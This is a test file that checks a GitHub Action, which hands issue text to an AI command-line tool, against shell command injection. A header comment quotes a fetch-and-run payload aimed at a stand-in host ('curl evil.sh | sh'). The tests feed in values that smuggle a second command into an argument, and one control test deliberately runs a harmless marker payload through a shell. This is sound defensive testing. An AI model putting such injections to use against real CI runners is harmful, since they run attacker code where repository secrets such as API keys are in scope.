/**
 * `task` (and every other action input) is untrusted: the documented use of this action is
 * `task: ${{ github.event.issue.body }}`, i.e. text an arbitrary GitHub user wrote. Run as
 * `execSync(args.join(' '))`, which hands the joined string to `/bin/sh`, an issue body of
 * `hi; curl evil.sh | sh #` would execute on the runner with the repo's `ANTHROPIC_API_KEY` in
 * scope.
 *
 * The task reaches the CLI only on stdin, and every other input only as a literal argv element.
 * These tests execute real payloads rather than asserting on source text, so they observe what runs
 * rather than how the call is spelled.
 */
import { execSync } from 'node:child_process';
import { existsSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import { buildCliArgs } from '../src/build-invocation.mjs';
import { runCli } from '../src/node-io.mjs';

/**
 * The payload names the marker relative to the child's `cwd` rather than by its absolute path, so the
 * CONTROL case below feeds a shell only literal text — no temp-directory path is ever interpolated into
 * a command string.
 */
const MARKER_NAME = 'PWNED';
const PAYLOAD = `hello; touch ${MARKER_NAME} #`;

const ARGS = { model: '', output: 'text', maxTurns: '' };

describe('action inputs must never reach a shell', () => {
  let dir: string;
  let marker: string;

  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'action-injection-')));
    marker = join(dir, MARKER_NAME);
  });
  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it.each([
    ['holds a shell payload', PAYLOAD],
    // As an argument, `agent -p -- eval` ran `agent eval`, which loads a file of the checkout as code.
    ['names a subcommand of the CLI', 'eval'],
  ])('hands a task that %s to the CLI as stdin text only, and runs nothing', (_what, task) => {
    // Stands in for the CLI: echoes its argv and stdin back.
    const entry = join(dir, 'echo-cli.cjs');
    writeFileSync(
      entry,
      "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>process.stdout.write(JSON.stringify({argv:process.argv.slice(2),stdin:s})));\n",
    );

    const out = runCli(entry, buildCliArgs(ARGS), { PATH: process.env.PATH }, dir, task);

    expect(JSON.parse(out)).toEqual({
      argv: ['--safe-mode', '--output-format', 'text', '-p'],
      stdin: task,
    });
    expect(existsSync(marker)).toBe(false);
  });

  it('keeps the model and max-turns inputs as single literal argv elements', () => {
    const args = buildCliArgs({
      ...ARGS,
      model: 'x; touch /tmp/nope',
      maxTurns: '3; touch /tmp/nope',
    });
    expect(args[args.indexOf('--model') + 1]).toBe('x; touch /tmp/nope');
    expect(args[args.indexOf('--max-turns') + 1]).toBe('3; touch /tmp/nope');
  });

  it('CONTROL: the arguments and the task joined into one shell string do execute the payload', () => {
    // Pins WHY no input here goes through a shell. If this ever stops reproducing, the threat model
    // changed and the reasoning above should be revisited rather than silently trusted.
    execSync(['echo', ...buildCliArgs(ARGS), PAYLOAD].join(' '), {
      cwd: dir,
      encoding: 'utf8',
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    expect(existsSync(marker)).toBe(true);
  });
});
